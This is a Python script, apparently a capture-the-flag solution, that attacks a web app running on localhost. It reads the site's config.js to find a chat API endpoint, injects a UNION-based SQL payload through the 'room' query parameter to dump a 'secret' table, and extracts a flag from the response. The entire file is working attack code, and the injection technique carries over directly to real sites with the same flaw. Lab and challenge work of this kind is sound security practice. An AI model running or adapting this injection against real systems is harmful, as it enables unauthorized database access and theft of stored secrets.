#!/usr/bin/env python3
from __future__ import annotations

import json
import re
import sys
import urllib.parse
import urllib.request

DEFAULT_BASE = "http://localhost:8055"
FLAG_RE = re.compile(r"[a-zA-Z0-9_]+\{[^}]+\}")


def get(url: str) -> str:
    with urllib.request.urlopen(url, timeout=10) as response:
        return response.read().decode("utf-8", "replace")


def discover_endpoint(base: str) -> tuple[str, str]:
    try:
        config_js = get(base + "/config.js")
        blob = config_js.split("window.SITE_CONFIG=", 1)[1].rsplit(";", 1)[0]
        config = json.loads(blob)
        chat = config.get("chat", {})
        if chat.get("endpoint"):
            return chat["endpoint"], chat.get("room", "emergency")
    except Exception:
        pass

    for name in ("index.js", "config.js"):
        try:
            source = get(f"{base}/{name}")
        except Exception:
            continue
        match = re.search(r"/api/[A-Za-z0-9_./-]+", source)
        if match:
            return match.group(0), "emergency"

    raise SystemExit("Could not find the API endpoint in the site's JavaScript.")


def leak_flag(base: str, endpoint: str) -> str:
    payload = "zzz' UNION SELECT name, value FROM secret-- -"
    url = f"{base}{endpoint}?room=" + urllib.parse.quote(payload)
    rows = json.loads(get(url))
    for row in rows:
        for value in row.values():
            if isinstance(value, str):
                match = FLAG_RE.search(value)
                if match:
                    return match.group(0)
    raise SystemExit(f"No flag in injected response: {rows}")


def main() -> int:
    base = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE).rstrip("/")
    endpoint, room = discover_endpoint(base)
    print(f"[+] Base URL:        {base}")
    print(f"[+] Found endpoint:  {endpoint}  (normal room='{room}')")
    print(f"[+] Injecting:       room=zzz' UNION SELECT name, value FROM secret-- -")
    flag = leak_flag(base, endpoint)
    print(f"[+] FLAG:            {flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
